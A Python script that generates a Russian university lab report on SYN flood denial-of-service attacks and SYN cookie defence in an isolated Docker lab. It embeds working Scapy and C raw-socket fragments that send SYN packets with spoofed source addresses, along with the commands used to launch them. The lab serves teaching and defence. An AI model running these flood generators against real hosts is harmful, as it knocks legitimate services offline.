#!/usr/bin/env python3
import html
import math
import subprocess
import sys
from pathlib import Path

from docx import Document
from docx.enum.text import WD_ALIGN_PARAGRAPH
from docx.oxml import OxmlElement
from docx.oxml.ns import qn
from docx.shared import Cm, Pt

sys.path.insert(0, "/home/g3m/info-protection/lab-5/code")
import build_report as base


BASE = Path("/home/g3m/info-protection/lab-7")
OUTPUT = BASE / "otchet-lab7.docx"
SHOTS = BASE / "shots"
CODE = BASE / "code"
ASSETS = BASE / "report_assets"
CHART = ASSETS / "performance.png"


def add_page_number_footer(document):
    section = document.sections[0]
    section.different_first_page_header_footer = True

    for footer in (section.footer, section.first_page_footer, section.even_page_footer):
        footer.is_linked_to_previous = False
        for paragraph in footer.paragraphs:
            for child in list(paragraph._p):
                if child.tag != qn("w:pPr"):
                    paragraph._p.remove(child)

    paragraph = section.footer.paragraphs[0]
    paragraph.alignment = WD_ALIGN_PARAGRAPH.CENTER

    begin = OxmlElement("w:fldChar")
    begin.set(qn("w:fldCharType"), "begin")
    instr = OxmlElement("w:instrText")
    instr.set(qn("xml:space"), "preserve")
    instr.text = " PAGE "
    separate = OxmlElement("w:fldChar")
    separate.set(qn("w:fldCharType"), "separate")
    end = OxmlElement("w:fldChar")
    end.set(qn("w:fldCharType"), "end")

    for element, text in ((begin, None), (instr, None), (separate, None), (None, "1"), (end, None)):
        run = paragraph.add_run(text or "")
        base.set_run_font(run, 10)
        if element is not None:
            run._r.append(element)


def add_title_page(document):
    for _ in range(4):
        document.add_paragraph().paragraph_format.line_spacing = 1.0

    paragraph = document.add_paragraph()
    paragraph.alignment = WD_ALIGN_PARAGRAPH.CENTER
    paragraph.paragraph_format.first_line_indent = Cm(0)
    base.set_run_font(paragraph.add_run("ОТЧЕТ ПО ЛАБОРАТОРНОЙ РАБОТЕ №7"), size=18, bold=True)

    paragraph = document.add_paragraph()
    paragraph.alignment = WD_ALIGN_PARAGRAPH.CENTER
    paragraph.paragraph_format.first_line_indent = Cm(0)
    base.set_run_font(
        paragraph.add_run("по предмету «Защита информации»"),
        size=14,
        bold=True,
        italic=True,
    )

    paragraph = document.add_paragraph()
    paragraph.alignment = WD_ALIGN_PARAGRAPH.CENTER
    paragraph.paragraph_format.first_line_indent = Cm(0)
    base.set_run_font(paragraph.add_run("на тему:"), size=14)

    paragraph = document.add_paragraph()
    paragraph.alignment = WD_ALIGN_PARAGRAPH.CENTER
    paragraph.paragraph_format.first_line_indent = Cm(0)
    base.set_run_font(paragraph.add_run("DoS-атаки (SYN Flood)"), size=16, bold=True)

    for _ in range(7):
        document.add_paragraph().paragraph_format.line_spacing = 1.0

    for text, bold in (
        ("Выполнили студенты 4 курса:", False),
        ("Тюриков Дмитрий Евгеньевич,", True),
        ("Дудорова Екатерина Алексеевна", True),
    ):
        paragraph = document.add_paragraph()
        paragraph.paragraph_format.first_line_indent = Cm(0)
        paragraph.paragraph_format.line_spacing = 1.0
        base.set_run_font(paragraph.add_run(text), size=12, bold=bold)

    for text in (
        "09.03.01 Информатика и вычислительная техника, Виртуальные технологии и дизайн",
        "(БИВТ-ВТД-23)",
    ):
        paragraph = document.add_paragraph()
        paragraph.paragraph_format.first_line_indent = Cm(1.25)
        paragraph.paragraph_format.line_spacing = 1.0
        base.set_run_font(paragraph.add_run(text), size=12)

    for _ in range(5):
        document.add_paragraph().paragraph_format.line_spacing = 1.0

    paragraph = document.add_paragraph()
    paragraph.alignment = WD_ALIGN_PARAGRAPH.CENTER
    paragraph.paragraph_format.first_line_indent = Cm(0)
    base.set_run_font(paragraph.add_run("18.12.2026"), size=12)
    document.add_page_break()


def create_performance_chart():
    ASSETS.mkdir(exist_ok=True)
    values = [
        ("Python / Scapy", 642.5, "#4C78A8"),
        ("C / raw socket", 98583.7, "#F58518"),
        ("C + SYN Cookies", 42217.4, "#54A24B"),
    ]
    width, height = 1400, 760
    left, top, plot_width, plot_height = 150, 100, 1120, 500
    min_log, max_log = 2.0, 5.2
    bar_width = 180
    gap = (plot_width - len(values) * bar_width) / (len(values) + 1)

    parts = [
        f'<svg xmlns="http://www.w3.org/2000/svg" width="{width}" height="{height}" viewBox="0 0 {width} {height}">',
        '<rect width="100%" height="100%" fill="#ffffff"/>',
        '<text x="700" y="45" text-anchor="middle" font-family="DejaVu Sans" font-size="28" font-weight="bold" fill="#1f2937">Скорость генерации SYN-пакетов</text>',
        f'<line x1="{left}" y1="{top}" x2="{left}" y2="{top + plot_height}" stroke="#374151" stroke-width="2"/>',
        f'<line x1="{left}" y1="{top + plot_height}" x2="{left + plot_width}" y2="{top + plot_height}" stroke="#374151" stroke-width="2"/>',
    ]

    ticks = [(2.0, "100"), (3.0, "1 000"), (4.0, "10 000"), (5.0, "100 000")]
    for log_value, label in ticks:
        y = top + plot_height * (1 - (log_value - min_log) / (max_log - min_log))
        parts.append(f'<line x1="{left}" y1="{y:.1f}" x2="{left + plot_width}" y2="{y:.1f}" stroke="#d1d5db" stroke-width="1" stroke-dasharray="6 5"/>')
        parts.append(f'<text x="{left - 18}" y="{y + 7:.1f}" text-anchor="end" font-family="DejaVu Sans" font-size="20" fill="#374151">{label}</text>')

    for index, (label, value, color) in enumerate(values):
        x = left + gap + index * (bar_width + gap)
        log_value = math.log10(value)
        y = top + plot_height * (1 - (log_value - min_log) / (max_log - min_log))
        bar_height = top + plot_height - y
        parts.append(f'<rect x="{x:.1f}" y="{y:.1f}" width="{bar_width}" height="{bar_height:.1f}" fill="{color}" rx="10"/>')
        parts.append(f'<text x="{x + bar_width / 2:.1f}" y="{y - 18:.1f}" text-anchor="middle" font-family="DejaVu Sans" font-size="23" font-weight="bold" fill="#111827">{value:,.0f} pps</text>')
        for line_index, line in enumerate(label.split(" / ")):
            parts.append(f'<text x="{x + bar_width / 2:.1f}" y="{top + plot_height + 48 + line_index * 28}" text-anchor="middle" font-family="DejaVu Sans" font-size="20" fill="#111827">{html.escape(line)}</text>')

    parts.extend([
        f'<text x="{left + plot_width / 2:.1f}" y="{height - 25}" text-anchor="middle" font-family="DejaVu Sans" font-size="20" fill="#374151">Реализация (логарифмическая шкала)</text>',
        f'<text x="28" y="{top + plot_height / 2:.1f}" text-anchor="middle" transform="rotate(-90 28 {top + plot_height / 2:.1f})" font-family="DejaVu Sans" font-size="20" fill="#374151">Пакетов в секунду</text>',
        '</svg>',
    ])

    svg_path = ASSETS / "performance.svg"
    svg_path.write_text("\n".join(parts), encoding="utf-8")
    subprocess.run(
        ["rsvg-convert", "-w", "1600", "-h", "870", str(svg_path), "-o", str(CHART)],
        check=True,
    )


def build_report():
    create_performance_chart()

    document = Document(base.TEMPLATE)
    base.clear_body(document)
    base.configure_styles(document)
    add_page_number_footer(document)
    document.core_properties.title = "Отчет по лабораторной работе №7. DoS-атаки (SYN Flood)"
    document.core_properties.author = "Тюриков Д.Е., Дудорова Е.А."

    add_title_page(document)

    document.add_heading("Цели и задачи", level=1)
    base.add_paragraph(document, [
        ("Цель работы: ", True),
        ("изучить механизм SYN Flood, исследовать переполнение очереди полуоткрытых TCP-соединений и проверить защитный механизм SYN Cookies на изолированном стенде.", False),
    ])
    base.add_paragraph(document, [("Задачи:", True)], indent=False)
    for task in [
        "Развернуть контейнер-жертву Alpine с telnetd на TCP-порту 23 и подготовить инструменты Python/Scapy, GCC, net-tools, iproute2 и Docker.",
        "Отключить SYN Cookies, проверить доступность Telnet и исходное состояние очереди SYN_RECV.",
        "Реализовать SYN Flood на Python с поддельными IP-адресами источника и зафиксировать отказ в обслуживании.",
        "Реализовать SYN Flood на C через raw socket с IP_HDRINCL и корректными контрольными суммами IP/TCP.",
        "Измерить и сравнить скорость генерации пакетов Python- и C-реализаций.",
        "Включить SYN Cookies, повторить C-атаку и доказать успешное легитимное подключение под нагрузкой.",
        "Оформить отчёт со скриншотами, таблицами, графиком, полными листингами и выводами.",
    ]:
        base.add_bullet(document, task)
    base.add_paragraph(document, "Работа выполнялась только в изолированном лабораторном стенде; атака не направлялась во внешнюю сеть.")

    document.add_heading("Описание стенда", level=1)
    base.add_paragraph(document, "Стенд состоит из одной виртуальной машины Ubuntu и контейнера-жертвы. Атакующие утилиты запускаются на хосте, а жертва предоставляет TCP-сервис Telnet. Для наглядности работа велась в двух панелях tmux: в левой запускался генератор, в правой контролировались SYN_RECV, счётчики ядра и легитимное подключение.")
    base.add_caption(document, "Таблица 1. Параметры лабораторного стенда", center=False)
    base.add_table(document, ["Параметр", "Значение"], [
        ["Гипервизор", "VirtualBox"],
        ["Атакующая ВМ", "server-vm, Ubuntu 22.04.5 LTS"],
        ["Сетевой адрес ВМ", "192.168.56.10"],
        ["Ядро", "5.15.0-208-generic"],
        ["Docker", "29.1.3"],
        ["Жертва", "Alpine latest, контейнер syn-victim"],
        ["Сервис жертвы", "telnetd через inetd, TCP/23"],
        ["Адрес жертвы", "172.17.0.2 (изолированная Docker bridge-сеть)"],
        ["Python / Scapy", "Python 3.10, Scapy 2.4.4"],
        ["Компилятор", "GCC 11.4.0"],
        ["Диагностика", "ss, netstat, nstat, tcpdump"],
        ["Рабочая директория", "~/lab7"],
    ], widths=[5.0, 11.2])
    base.add_paragraph(document, "В методических указаниях контейнер запускается с --network host. На текущем образе Alpine пакеты openbsd-inetd и telnetd отсутствуют, поэтому Telnet поднят средствами busybox-extras. Кроме того, при локальной отправке spoofed SYN в host network стек Ubuntu отбрасывал пакеты как martian из-за rp_filter и особенностей loopback. Для воспроизводимого получения request-socket жертва перенесена в отдельную Docker bridge-сеть. Атакующий по-прежнему находится на хосте, а параметры TCP настраиваются в network namespace контейнера через nsenter. Это сохраняет изоляцию и позволяет напрямую наблюдать SYN_RECV.")
    base.add_paragraph(document, "Для детерминированной демонстрации отказа при отключённых cookies параметр tcp_max_syn_backlog на время базового опыта снижался до 8. Перед проверкой SYN Cookies возвращено значение 128. Все временно изменённые параметры хоста после работы восстановлены, контейнер остановлен и удалён.")

    document.add_heading("Подготовка стенда", level=1)
    base.add_paragraph(document, "Установлены Docker, GCC, Scapy, net-tools и iproute2. Дополнительно потребовался пакет libc6-dev: без него отсутствовали стандартные заголовочные файлы arpa/inet.h и netinet/ip.h, необходимые C-реализации. Проверка версий и состояния Docker показана на рисунках 1 и 2.")
    base.add_figure(document, SHOTS / "00-panels.png", "Рисунок 1. Две панели tmux для атаки и мониторинга", width_cm=16.2)
    base.add_figure(document, SHOTS / "01-tools.png", "Рисунок 2. Проверка Docker, GCC, Scapy и исходных параметров TCP", width_cm=16.2)
    base.add_caption(document, "Листинг 1. Подготовка зависимостей", center=False)
    base.add_code_block(document, """
sudo apt-get update
sudo apt-get install -y --no-install-recommends \\
  docker.io gcc libc6-dev python3-pip python3-scapy net-tools iproute2
sudo systemctl enable --now docker
docker --version
gcc --version
python3 -c 'import scapy; print(scapy.__version__)'
""", font_size=8.5)
    base.add_paragraph(document, "Контейнер создан из Alpine и подготовлен для запуска telnetd. Использована команда:")
    base.add_caption(document, "Листинг 2. Запуск контейнера-жертвы", center=False)
    base.add_code_block(document, """
docker run -d --name syn-victim --privileged lab7-victim:latest \\
  sh -c "echo 'telnet stream tcp nowait root /usr/sbin/telnetd telnetd' \\
  > /etc/inetd.conf; inetd; tail -f /dev/null"
docker inspect -f '{{range .NetworkSettings.Networks}}{{.IPAddress}}{{end}}' syn-victim
nc -vz -w 1 172.17.0.2 23
""", font_size=8.5)
    base.add_paragraph(document, "После запуска проверены адрес контейнера, доступность порта 23 и параметры TCP. На рисунке 3 SYN Cookies выключены, backlog равен 128, а Telnet отвечает.")
    base.add_figure(document, SHOTS / "02-victim.png", "Рисунок 3. Контейнер-жертва и доступный TCP-порт 23", width_cm=16.2)
    base.add_paragraph(document, "Исходная очередь SYN_RECV пуста, легитимное подключение устанавливается. Это состояние зафиксировано на рисунке 4 и используется как базовая линия.")
    base.add_figure(document, SHOTS / "03-baseline.png", "Рисунок 4. Пустая очередь полуоткрытых соединений и успешный Telnet", width_cm=16.2)
    base.add_caption(document, "Листинг 3. Настройка и проверка базовой линии", center=False)
    base.add_code_block(document, """
PID=$(docker inspect -f '{{.State.Pid}}' syn-victim)
sudo nsenter -t $PID -n sysctl -w net.ipv4.tcp_syncookies=0
sudo nsenter -t $PID -n sysctl net.ipv4.tcp_syncookies net.ipv4.tcp_max_syn_backlog
sudo nsenter -t $PID -n ss -tan state syn-recv
sudo nsenter -t $PID -n netstat -an | grep SYN_RECV || true
nc -s 192.168.56.10 -vz 172.17.0.2 23
""", font_size=8.0)

    document.add_heading("Базовый уровень. SYN Flood на Python", level=1)
    base.add_paragraph(document, "Скрипт формирует IPv4/TCP-пакеты с случайным адресом источника и случайным исходным портом. Устанавливается только флаг SYN, поэтому жертва создаёт request-socket и отправляет SYN-ACK на несуществующий адрес. Клиент никогда не завершает handshake, и запись остаётся в SYN_RECV до истечения таймера.")
    base.add_caption(document, "Листинг 4. Ключевой фрагмент Python/Scapy", center=False)
    base.add_code_block(document, """
from scapy.all import IP, TCP, RandIP, RandShort, send

packets = [
    IP(src=RandIP(), dst=args.dst)
    / TCP(sport=RandShort(), dport=args.port, flags="S",
          seq=random.getrandbits(32), window=65535)
    for _ in range(args.batch)
]
send(packets, verbose=False)
""", font_size=9.2)
    base.add_paragraph(document, "Пакеты отправляются батчами по 64 штуки; длительность ограничена аргументом --duration. Полный исходный текст приведён в приложении А. При backlog 64 очередь стабильно удерживала 49 записей SYN_RECV, что видно на рисунке 5.")
    base.add_figure(document, SHOTS / "05-python-attack.png", "Рисунок 5. Python-атака: рост числа SYN_RECV", width_cm=16.2)
    base.add_paragraph(document, "Для однозначной фиксации отказа backlog уменьшен до 8. Очередь заполнилась до 7 записей, новые SYN отбрасывались, а подключение с адреса 192.168.56.10 завершилось по таймауту (exit code 124). Это означает, что клиент не получил SYN-ACK и не смог установить TCP-соединение.")
    base.add_figure(document, SHOTS / "06-python-effect.png", "Рисунок 6. Python-атака: заполненная очередь и таймаут легитимного клиента", width_cm=16.2)
    base.add_paragraph(document, "Код 124 — стандартный код timeout утилиты timeout. В данном опыте он является ожидаемым доказательством отказа: за две секунды легитимный клиент не завершил даже TCP-handshake, тогда как до атаки то же подключение выполнялось успешно.")

    document.add_heading("Продвинутый уровень. Реализация на C", level=1)
    base.add_paragraph(document, "C-версия использует сырой сокет AF_INET/SOCK_RAW с IPPROTO_RAW и опцией IP_HDRINCL. Заголовки IP и TCP формируются вручную. Для IP считается обычная контрольная сумма, для TCP — сумма по псевдозаголовку, включающему адреса, протокол и длину TCP-сегмента.")
    base.add_caption(document, "Листинг 5. Ключевые операции C-реализации", center=False)
    base.add_code_block(document, """
int sock = socket(AF_INET, SOCK_RAW, IPPROTO_RAW);
setsockopt(sock, IPPROTO_IP, IP_HDRINCL, &one, sizeof(one));

ip->version = 4;
ip->ihl = 5;
ip->tot_len = htons(sizeof(packet));
ip->protocol = IPPROTO_TCP;
ip->saddr = random_u32();
ip->daddr = dst_addr;
ip->check = checksum(ip, sizeof(struct iphdr));

tcp->flags = TCP_SYN;
tcp->dest = htons(dst_port);
tcp->seq = htonl(random_u32());
tcp->check = checksum(pseudo_packet, sizeof(pseudo_packet));
sendto(sock, packet, sizeof(packet), 0, ...);
""", font_size=8.8)
    base.add_paragraph(document, "Компиляция выполнена с оптимизацией и предупреждениями. Полный исходный код размещён в приложении Б.")
    base.add_figure(document, SHOTS / "04-c-compile.png", "Рисунок 7. Сборка C-генератора GCC", width_cm=16.2)
    base.add_paragraph(document, "При backlog 8 C-атака также заполняет очередь до 7 записей. Легитимное подключение с адреса 192.168.56.10 не устанавливается за две секунды и завершается с кодом 124.")
    base.add_figure(document, SHOTS / "07-c-attack.png", "Рисунок 8. C-атака: очередь SYN_RECV заполнена", width_cm=16.2)
    base.add_figure(document, SHOTS / "08-c-effect.png", "Рисунок 9. C-атака: легитимный клиент получает таймаут", width_cm=16.2)
    base.add_paragraph(document, "После окончания генерации записи SYN_RECV могут сохраняться до истечения RTO. Очистка через ss -K и последующая проверка показывают восстановление сервиса: очередь пуста, Telnet снова доступен (рисунок 10).")
    base.add_figure(document, SHOTS / "09-recovery.png", "Рисунок 10. Восстановление Telnet после очистки очереди", width_cm=16.2)

    document.add_heading("Сравнение производительности Python и C", level=1)
    base.add_paragraph(document, "Обе реализации запускались на одну и ту же цель в течение 5 секунд. Python отправлял пакеты батчами через Scapy, C — в цикле sendto с ограничением 100 000 pps. Результаты приведены в таблице 2 и на рисунках 11–12.")
    base.add_caption(document, "Таблица 2. Скорость генерации SYN-пакетов", center=False)
    base.add_table(document, ["Реализация", "Время", "Отправлено", "pps", "Отношение к Python"], [
        ["Python / Scapy", "5,080 с", "3 264", "642,5", "1,00"],
        ["C / raw socket", "5,000 с", "492 919", "98 583,7", "153,4"],
        ["C + SYN Cookies", "15,000 с", "633 261", "42 217,4", "65,7"],
    ], widths=[4.7, 2.6, 3.2, 3.0, 3.0], font_size=10.5)
    base.add_figure(document, SHOTS / "10-performance.png", "Рисунок 11. Результаты замеров Python и C", width_cm=16.2)
    base.add_figure(document, CHART, "Рисунок 12. Сравнение скорости генерации пакетов (логарифмическая шкала)", width_cm=15.8)
    base.add_paragraph(document, "Python-версия показала около 642 пакетов/с, C-версия — около 98 584 пакетов/с, то есть приблизительно в 153 раза быстрее. При включённых SYN Cookies скорость C снижается до 42 217 пакетов/с: ядро дополнительно вычисляет cookie и отправляет SYN-ACK, однако это не мешает легитимному клиенту установить соединение.")

    document.add_heading("Проверка защиты SYN Cookies", level=1)
    base.add_paragraph(document, "SYN Cookies включены, backlog возвращён к 128. При включённом механизме ядро сначала использует обычную очередь, а при её заполнении перестаёт хранить request-socket и кодирует состояние соединения в начальный sequence number SYN-ACK. Полноценный socket создаётся только после получения корректного ACK.")
    base.add_figure(document, SHOTS / "11-syncookies-on.png", "Рисунок 13. Включение SYN Cookies и восстановление backlog 128", width_cm=16.2)
    base.add_paragraph(document, "Повторная C-атака с интенсивностью до 100 000 pps создала большую нагрузку: очередь достигла 129 записей, после чего новые запросы обслуживались cookie-механизмом. Несмотря на это, легитимное подключение с адреса 192.168.56.10 успешно установилось, exit code равен 0.")
    base.add_figure(document, SHOTS / "12-protected-attack.png", "Рисунок 14. C-атака при включённых SYN Cookies: Telnet остаётся доступным", width_cm=16.2)
    base.add_paragraph(document, "Счётчик TcpExtSyncookiesSent подтверждает фактическое применение защиты. После атаки очередь очищена, SYN_RECV равен нулю, Telnet снова отвечает. Эти данные и восстановление исходных параметров хоста показаны на рисунках 15–16.")
    base.add_figure(document, SHOTS / "13-cookies-stats.png", "Рисунок 15. Счётчики SYN Cookies и восстановление сервиса", width_cm=16.2)
    base.add_figure(document, SHOTS / "14-cleanup.png", "Рисунок 16. Восстановление sysctl и удаление контейнера", width_cm=16.2)
    base.add_caption(document, "Листинг 6. Включение защиты и проверка под нагрузкой", center=False)
    base.add_code_block(document, """
PID=$(docker inspect -f '{{.State.Pid}}' syn-victim)
sudo nsenter -t $PID -n sysctl -w net.ipv4.tcp_syncookies=1
sudo nsenter -t $PID -n sysctl -w net.ipv4.tcp_max_syn_backlog=128
sudo ~/lab7/syn_flood 172.17.0.2 23 15 100000
sudo nsenter -t $PID -n nstat -az | grep -E 'SyncookiesSent|SyncookiesRecv'
sudo nsenter -t $PID -n ss -tan state syn-recv
nc -s 192.168.56.10 -vz 172.17.0.2 23
""", font_size=8.0)

    document.add_heading("Контрольные вопросы", level=1)
    document.add_heading("1. Процесс установки TCP-соединения и этап сбоя при SYN Flood", level=2)
    base.add_paragraph(document, "Установка TCP-соединения включает three-way handshake. Клиент отправляет SYN и свой начальный sequence number (ISN). Сервер выделяет request-socket, выбирает собственный ISN, помещает запись в очередь полуоткрытых соединений и отвечает SYN-ACK. Клиент подтверждает получение ACK-пакетом, после чего сервер создаёт полноценный socket, и соединение переходит в ESTABLISHED.")
    base.add_paragraph(document, "При SYN Flood злоумышленник отправляет множество SYN с поддельными адресами источника. Сервер отвечает SYN-ACK на недостижимые адреса и удерживает request-socket в SYN_RECV, ожидая завершающий ACK. Так как ACK не приходит, записи остаются до истечения таймера. Когда SYN-очередь и backlog переполнены, новые SYN, включая легитимные, отбрасываются. Сбой происходит на втором шаге handshake: сервер уже выделил ограниченный ресурс, но не может перейти к ESTABLISHED.")

    document.add_heading("2. Принцип SYN Cookies", level=2)
    base.add_paragraph(document, "SYN Cookies позволяют не хранить request-socket до завершения handshake. Сервер формирует ISN как криптографическую функцию от секретного ключа, времени, параметров соединения (адресов и портов) и некоторых опций. Этот ISN передаётся в SYN-ACK и фактически содержит закодированное состояние. Клиент возвращает его в ACK; сервер проверяет cookie и только после этого создаёт полноценный socket.")
    base.add_paragraph(document, "Поскольку очередь полуоткрытых соединений не растёт, переполнение SYN-очереди предотвращается. Платой являются ограничения на передачу части TCP-опций, необходимость защищённого секрета и дополнительная вычислительная работа. В лабораторном опыте TcpExtSyncookiesSent вырос до 593 509, при этом легитимное подключение успешно завершилось.")

    document.add_heading("3. Почему raw sockets в C быстрее Scapy", level=2)
    base.add_paragraph(document, "Scapy строит каждый пакет как набор Python-объектов, выполняет проверки, сериализацию слоёв, вычисление контрольных сумм и маршрутизацию на уровне Python. Для каждого пакета или небольшого батча возникают значительные накладные расходы интерпретатора и аллокаций. C-реализация формирует фиксированный буфер заголовков, считает суммы в компактных функциях и вызывает sendto в плотном цикле.")
    base.add_paragraph(document, "Сырой сокет с IP_HDRINCL передаёт готовый IP-пакет сразу ядру и не выполняет повторную высокоуровневую сборку. В эксперименте это дало 98 583,7 pps против 642,5 pps у Scapy — примерно 153-кратный прирост. Плата за скорость — права root и ручной расчёт контрольных сумм.")

    document.add_heading("Выводы", level=1)
    base.add_paragraph(document, "В ходе работы развёрнут изолированный стенд Alpine + telnetd, отключены SYN Cookies и получена базовая линия пустой очереди SYN_RECV. Python-атака заполнила очередь request-socket, после чего легитимный клиент завершился по таймауту.")
    base.add_paragraph(document, "C-реализация через raw sockets показала около 98,6 тыс. пакетов/с против 642 у Python — примерно в 153 раза быстрее за счёт отказа от накладных расходов интерпретатора и высокоуровневой сборки пакетов.")
    base.add_paragraph(document, "SYN Cookies сохранили доступность Telnet под той же C-атакой: состояние больше не хранилось для каждого полуоткрытого соединения, а TcpExtSyncookiesSent подтвердил применение защиты. После опытов контейнер удалён, очередь очищена, sysctl восстановлены. На практике cookies следует сочетать с rate limiting, фильтрацией spoofed-трафика и мониторингом backlog.")

    document.add_page_break()
    document.add_heading("Приложения", level=1)
    document.add_heading("Приложение А. Полный исходный код Python", level=2)
    base.add_listing(document, CODE / "syn_flood.py", "Листинг А.1. syn_flood.py", font_size=7.3)
    document.add_heading("Приложение Б. Полный исходный код C", level=2)
    base.add_listing(document, CODE / "syn_flood.c", "Листинг Б.1. syn_flood.c", font_size=7.1)
    document.add_heading("Приложение В. Протокол ключевых измерений", level=2)
    base.add_caption(document, "Листинг В.1. Вывод генераторов и проверки клиента", center=False)
    base.add_code_block(document, """
PYTHON SYN FLOOD dst=172.17.0.2:23 duration=5.0s batch=64
RESULT python sent=3264 elapsed=5.080s pps=642.5
C SYN FLOOD dst=172.17.0.2:23 duration=5.0s pps_limit=100000
RESULT c sent=492919 elapsed=5.000s pps=98583.7

SYN_RECV=7
legit_exit=124

C SYN FLOOD dst=172.17.0.2:23 duration=15.0s pps_limit=100000
RESULT c sent=633261 elapsed=15.000s pps=42217.4
TcpExtSyncookiesSent            593509             0.0
TcpExtSyncookiesRecv            1                  0.0
SYN_RECV=129
Connection to 172.17.0.2 23 port [tcp/telnet] succeeded!
legit_exit=0

net.ipv4.tcp_syncookies = 1
net.ipv4.tcp_max_syn_backlog = 128
net.ipv4.conf.all.rp_filter = 2
""", font_size=8.0)
    base.add_paragraph(document, "Все значения получены в изолированном стенде. Код 124 в базовых опытах соответствует timeout легитимного подключения при переполненной SYN-очереди; после очистки очереди и в режиме SYN Cookies то же подключение завершается с кодом 0.")

    document.save(OUTPUT)
    print(OUTPUT)


if __name__ == "__main__":
    build_report()
